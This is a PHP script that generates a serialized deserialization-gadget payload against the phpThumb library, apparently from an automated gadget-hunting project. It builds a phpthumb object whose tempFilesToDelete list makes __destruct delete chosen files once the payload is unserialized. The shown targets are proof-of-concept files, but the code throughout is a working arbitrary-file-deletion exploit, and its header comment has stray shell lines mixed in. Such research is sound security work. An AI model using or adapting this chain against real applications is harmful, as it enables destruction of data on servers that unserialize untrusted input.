<?php
/**
 * PHP deserialization-chain payload generator
 * project: phpthumb  chain: fd-x1
 * chain: Exhaustive positive FD chain: phpthumb::__destruct -> purgeTempFiles -> unlink. set -eu cd "$(dirname "$0")/../.." PROJECT=$(pwd) export PATH=/data/phpggc-hunt/bin:$PATH
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fd-x1.php > payload.ser
 */

namespace {
#[\AllowDynamicProperties]
class phpthumb {
    public $src;
    public $new;
    public $w;
    public $h;
    public $wp;
    public $hp;
    public $wl;
    public $hl;
    public $ws;
    public $hs;
    public $f;
    public $q;
    public $sx;
    public $sy;
    public $sw;
    public $sh;
    public $zc;
    public $ica;
    public $bc;
    public $bg;
    public $fltr;
    public $goto;
    public $err;
    public $xto;
    public $ra;
    public $ar;
    public $aoe;
    public $far;
    public $iar;
    public $maxb;
    public $down;
    public $md5s;
    public $sfn;
    public $dpi;
    public $sia;
    public $file;
    public $phpThumbDebug;
    public $config_cache_directory;
    public $config_cache_directory_depth;
    public $config_cache_disable_warning;
    public $config_cache_source_enabled;
    public $config_cache_source_directory;
    public $config_temp_directory;
    public $config_document_root;
    public $config_output_format;
    public $config_output_maxwidth;
    public $config_output_maxheight;
    public $config_output_interlace;
    public $config_error_image_width;
    public $config_error_image_height;
    public $config_error_message_image_default;
    public $config_error_bgcolor;
    public $config_error_textcolor;
    public $config_error_fontsize;
    public $config_error_die_on_error;
    public $config_error_silent_die_on_error;
    public $config_error_die_on_source_failure;
    public $config_nohotlink_enabled;
    public $config_nohotlink_valid_domains;
    public $config_nohotlink_erase_image;
    public $config_nohotlink_text_message;
    public $config_nooffsitelink_enabled;
    public $config_nooffsitelink_valid_domains;
    public $config_nooffsitelink_require_refer;
    public $config_nooffsitelink_erase_image;
    public $config_nooffsitelink_watermark_src;
    public $config_nooffsitelink_text_message;
    public $config_border_hexcolor;
    public $config_background_hexcolor;
    public $config_ttf_directory;
    public $config_max_source_pixels;
    public $config_use_exif_thumbnail_for_speed;
    public $config_allow_local_http_src;
    public $config_imagemagick_path;
    public $config_prefer_imagemagick;
    public $config_imagemagick_use_thumbnail;
    public $config_cache_maxage;
    public $config_cache_maxsize;
    public $config_cache_maxfiles;
    public $config_cache_source_filemtime_ignore_local;
    public $config_cache_source_filemtime_ignore_remote;
    public $config_cache_default_only_suffix;
    public $config_cache_force_passthru;
    public $config_cache_prefix;
    public $config_mysql_extension;
    public $config_mysql_query;
    public $config_mysql_hostname;
    public $config_mysql_username;
    public $config_mysql_password;
    public $config_mysql_database;
    public $config_high_security_enabled;
    public $config_high_security_password;
    public $config_high_security_url_separator;
    public $config_disable_debug;
    public $config_allow_src_above_docroot;
    public $config_allow_src_above_phpthumb;
    public $config_auto_allow_symlinks;
    public $config_additional_allowed_dirs;
    public $config_file_create_mask;
    public $config_dir_create_mask;
    public $config_http_fopen_timeout;
    public $config_http_follow_redirect;
    public $config_disable_pathinfo_parsing;
    public $config_disable_imagecopyresampled;
    public $config_disable_onlycreateable_passthru;
    public $config_disable_realpath;
    public $config_http_user_agent;
    public $debugmessages;
    public $debugtiming;
    public $fatalerror;
    public $thumbnailQuality;
    public $thumbnailFormat;
    public $sourceFilename;
    public $rawImageData;
    public $IMresizedData;
    public $outputImageData;
    public $useRawIMoutput;
    public $gdimg_output;
    public $gdimg_source;
    public $getimagesizeinfo;
    public $source_width;
    public $source_height;
    public $thumbnailCropX;
    public $thumbnailCropY;
    public $thumbnailCropW;
    public $thumbnailCropH;
    public $exif_thumbnail_width;
    public $exif_thumbnail_height;
    public $exif_thumbnail_type;
    public $exif_thumbnail_data;
    public $exif_raw_data;
    public $thumbnail_width;
    public $thumbnail_height;
    public $thumbnail_image_width;
    public $thumbnail_image_height;
    public $tempFilesToDelete;
    public $cache_filename;
    public $AlphaCapableFormats;
    public $is_alpha;
    public $iswindows;
    public $issafemode;
    public $php_memory_limit;
    public $phpthumb_version;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('phpthumb'))->newInstanceWithoutConstructor();
$v1->__props = ["src", "new", "w", "h", "wp", "hp", "wl", "hl", "ws", "hs", "f", "q", "sx", "sy", "sw", "sh", "zc", "ica", "bc", "bg", "fltr", "goto", "err", "xto", "ra", "ar", "aoe", "far", "iar", "maxb", "down", "md5s", "sfn", "dpi", "sia", "file", "phpThumbDebug", "config_cache_directory", "config_cache_directory_depth", "config_cache_disable_warning", "config_cache_source_enabled", "config_cache_source_directory", "config_temp_directory", "config_document_root", "config_output_format", "config_output_maxwidth", "config_output_maxheight", "config_output_interlace", "config_error_image_width", "config_error_image_height", "config_error_message_image_default", "config_error_bgcolor", "config_error_textcolor", "config_error_fontsize", "config_error_die_on_error", "config_error_silent_die_on_error", "config_error_die_on_source_failure", "config_nohotlink_enabled", "config_nohotlink_valid_domains", "config_nohotlink_erase_image", "config_nohotlink_text_message", "config_nooffsitelink_enabled", "config_nooffsitelink_valid_domains", "config_nooffsitelink_require_refer", "config_nooffsitelink_erase_image", "config_nooffsitelink_watermark_src", "config_nooffsitelink_text_message", "config_border_hexcolor", "config_background_hexcolor", "config_ttf_directory", "config_max_source_pixels", "config_use_exif_thumbnail_for_speed", "config_allow_local_http_src", "config_imagemagick_path", "config_prefer_imagemagick", "config_imagemagick_use_thumbnail", "config_cache_maxage", "config_cache_maxsize", "config_cache_maxfiles", "config_cache_source_filemtime_ignore_local", "config_cache_source_filemtime_ignore_remote", "config_cache_default_only_suffix", "config_cache_force_passthru", "config_cache_prefix", "config_mysql_extension", "config_mysql_query", "config_mysql_hostname", "config_mysql_username", "config_mysql_password", "config_mysql_database", "config_high_security_enabled", "config_high_security_password", "config_high_security_url_separator", "config_disable_debug", "config_allow_src_above_docroot", "config_allow_src_above_phpthumb", "config_auto_allow_symlinks", "config_additional_allowed_dirs", "config_file_create_mask", "config_dir_create_mask", "config_http_fopen_timeout", "config_http_follow_redirect", "config_disable_pathinfo_parsing", "config_disable_imagecopyresampled", "config_disable_onlycreateable_passthru", "config_disable_realpath", "config_http_user_agent", "debugmessages", "debugtiming", "fatalerror", "thumbnailQuality", "thumbnailFormat", "sourceFilename", "rawImageData", "IMresizedData", "outputImageData", "useRawIMoutput", "gdimg_output", "gdimg_source", "getimagesizeinfo", "source_width", "source_height", "thumbnailCropX", "thumbnailCropY", "thumbnailCropW", "thumbnailCropH", "exif_thumbnail_width", "exif_thumbnail_height", "exif_thumbnail_type", "exif_thumbnail_data", "exif_raw_data", "thumbnail_width", "thumbnail_height", "thumbnail_image_width", "thumbnail_image_height", "tempFilesToDelete", "cache_filename", "AlphaCapableFormats", "is_alpha", "iswindows", "issafemode", "php_memory_limit", "phpthumb_version"];
setp($v1, "src", null);
setp($v1, "new", null);
setp($v1, "w", null);
setp($v1, "h", null);
setp($v1, "wp", null);
setp($v1, "hp", null);
setp($v1, "wl", null);
setp($v1, "hl", null);
setp($v1, "ws", null);
setp($v1, "hs", null);
setp($v1, "f", null);
setp($v1, "q", -1);
setp($v1, "sx", null);
setp($v1, "sy", null);
setp($v1, "sw", null);
setp($v1, "sh", null);
setp($v1, "zc", null);
setp($v1, "ica", null);
setp($v1, "bc", null);
setp($v1, "bg", null);
setp($v1, "fltr", []);
setp($v1, "goto", null);
setp($v1, "err", null);
setp($v1, "xto", null);
setp($v1, "ra", null);
setp($v1, "ar", null);
setp($v1, "aoe", null);
setp($v1, "far", null);
setp($v1, "iar", null);
setp($v1, "maxb", null);
setp($v1, "down", null);
setp($v1, "md5s", null);
setp($v1, "sfn", 0);
setp($v1, "dpi", 150);
setp($v1, "sia", null);
setp($v1, "file", null);
setp($v1, "phpThumbDebug", null);
setp($v1, "config_cache_directory", null);
setp($v1, "config_cache_directory_depth", 0);
setp($v1, "config_cache_disable_warning", true);
setp($v1, "config_cache_source_enabled", false);
setp($v1, "config_cache_source_directory", null);
setp($v1, "config_temp_directory", null);
setp($v1, "config_document_root", null);
setp($v1, "config_output_format", "jpeg");
setp($v1, "config_output_maxwidth", 0);
setp($v1, "config_output_maxheight", 0);
setp($v1, "config_output_interlace", true);
setp($v1, "config_error_image_width", 400);
setp($v1, "config_error_image_height", 100);
setp($v1, "config_error_message_image_default", "");
setp($v1, "config_error_bgcolor", "CCCCFF");
setp($v1, "config_error_textcolor", "FF0000");
setp($v1, "config_error_fontsize", 1);
setp($v1, "config_error_die_on_error", false);
setp($v1, "config_error_silent_die_on_error", false);
setp($v1, "config_error_die_on_source_failure", true);
setp($v1, "config_nohotlink_enabled", true);
setp($v1, "config_nohotlink_valid_domains", []);
setp($v1, "config_nohotlink_erase_image", true);
setp($v1, "config_nohotlink_text_message", "Off-server thumbnailing is not allowed");
setp($v1, "config_nooffsitelink_enabled", false);
setp($v1, "config_nooffsitelink_valid_domains", []);
setp($v1, "config_nooffsitelink_require_refer", false);
setp($v1, "config_nooffsitelink_erase_image", true);
setp($v1, "config_nooffsitelink_watermark_src", "");
setp($v1, "config_nooffsitelink_text_message", "Off-server linking is not allowed");
setp($v1, "config_border_hexcolor", "000000");
setp($v1, "config_background_hexcolor", "FFFFFF");
setp($v1, "config_ttf_directory", "./fonts");
setp($v1, "config_max_source_pixels", null);
setp($v1, "config_use_exif_thumbnail_for_speed", false);
setp($v1, "config_allow_local_http_src", false);
setp($v1, "config_imagemagick_path", null);
setp($v1, "config_prefer_imagemagick", true);
setp($v1, "config_imagemagick_use_thumbnail", true);
setp($v1, "config_cache_maxage", null);
setp($v1, "config_cache_maxsize", null);
setp($v1, "config_cache_maxfiles", null);
setp($v1, "config_cache_source_filemtime_ignore_local", false);
setp($v1, "config_cache_source_filemtime_ignore_remote", true);
setp($v1, "config_cache_default_only_suffix", false);
setp($v1, "config_cache_force_passthru", true);
setp($v1, "config_cache_prefix", "");
setp($v1, "config_mysql_extension", null);
setp($v1, "config_mysql_query", null);
setp($v1, "config_mysql_hostname", null);
setp($v1, "config_mysql_username", null);
setp($v1, "config_mysql_password", null);
setp($v1, "config_mysql_database", null);
setp($v1, "config_high_security_enabled", true);
setp($v1, "config_high_security_password", null);
setp($v1, "config_high_security_url_separator", "&");
setp($v1, "config_disable_debug", true);
setp($v1, "config_allow_src_above_docroot", false);
setp($v1, "config_allow_src_above_phpthumb", true);
setp($v1, "config_auto_allow_symlinks", true);
setp($v1, "config_additional_allowed_dirs", []);
setp($v1, "config_file_create_mask", 493);
setp($v1, "config_dir_create_mask", 493);
setp($v1, "config_http_fopen_timeout", 10);
setp($v1, "config_http_follow_redirect", true);
setp($v1, "config_disable_pathinfo_parsing", false);
setp($v1, "config_disable_imagecopyresampled", false);
setp($v1, "config_disable_onlycreateable_passthru", false);
setp($v1, "config_disable_realpath", false);
setp($v1, "config_http_user_agent", "Mozilla/5.0 (Windows; U; Windows NT 5.1; en-US; rv:1.7.12) Gecko/20050915 Firefox/1.0.7");
setp($v1, "debugmessages", []);
setp($v1, "debugtiming", []);
setp($v1, "fatalerror", null);
setp($v1, "thumbnailQuality", -1);
setp($v1, "thumbnailFormat", null);
setp($v1, "sourceFilename", null);
setp($v1, "rawImageData", null);
setp($v1, "IMresizedData", null);
setp($v1, "outputImageData", null);
setp($v1, "useRawIMoutput", false);
setp($v1, "gdimg_output", null);
setp($v1, "gdimg_source", null);
setp($v1, "getimagesizeinfo", null);
setp($v1, "source_width", null);
setp($v1, "source_height", null);
setp($v1, "thumbnailCropX", null);
setp($v1, "thumbnailCropY", null);
setp($v1, "thumbnailCropW", null);
setp($v1, "thumbnailCropH", null);
setp($v1, "exif_thumbnail_width", null);
setp($v1, "exif_thumbnail_height", null);
setp($v1, "exif_thumbnail_type", null);
setp($v1, "exif_thumbnail_data", null);
setp($v1, "exif_raw_data", null);
setp($v1, "thumbnail_width", null);
setp($v1, "thumbnail_height", null);
setp($v1, "thumbnail_image_width", null);
setp($v1, "thumbnail_image_height", null);
setp($v1, "tempFilesToDelete", [0 => "/data/phpggc-hunt/projects/phpthumb/exh/proof/fd-x1/a/b/c/pThumb-fd-x1-DELETE_ME.txt", 1 => "/data/phpggc-hunt/projects/phpthumb/exh/proof/fd-x1/a/b/c/keep-fd-x1.txt"]);
setp($v1, "cache_filename", null);
setp($v1, "AlphaCapableFormats", [0 => "png", 1 => "ico", 2 => "gif", 3 => "webp", 4 => "avif"]);
setp($v1, "is_alpha", false);
setp($v1, "iswindows", null);
setp($v1, "issafemode", null);
setp($v1, "php_memory_limit", null);
setp($v1, "phpthumb_version", "1.7.24-202506091232");

echo hunt_ws($v1);
}
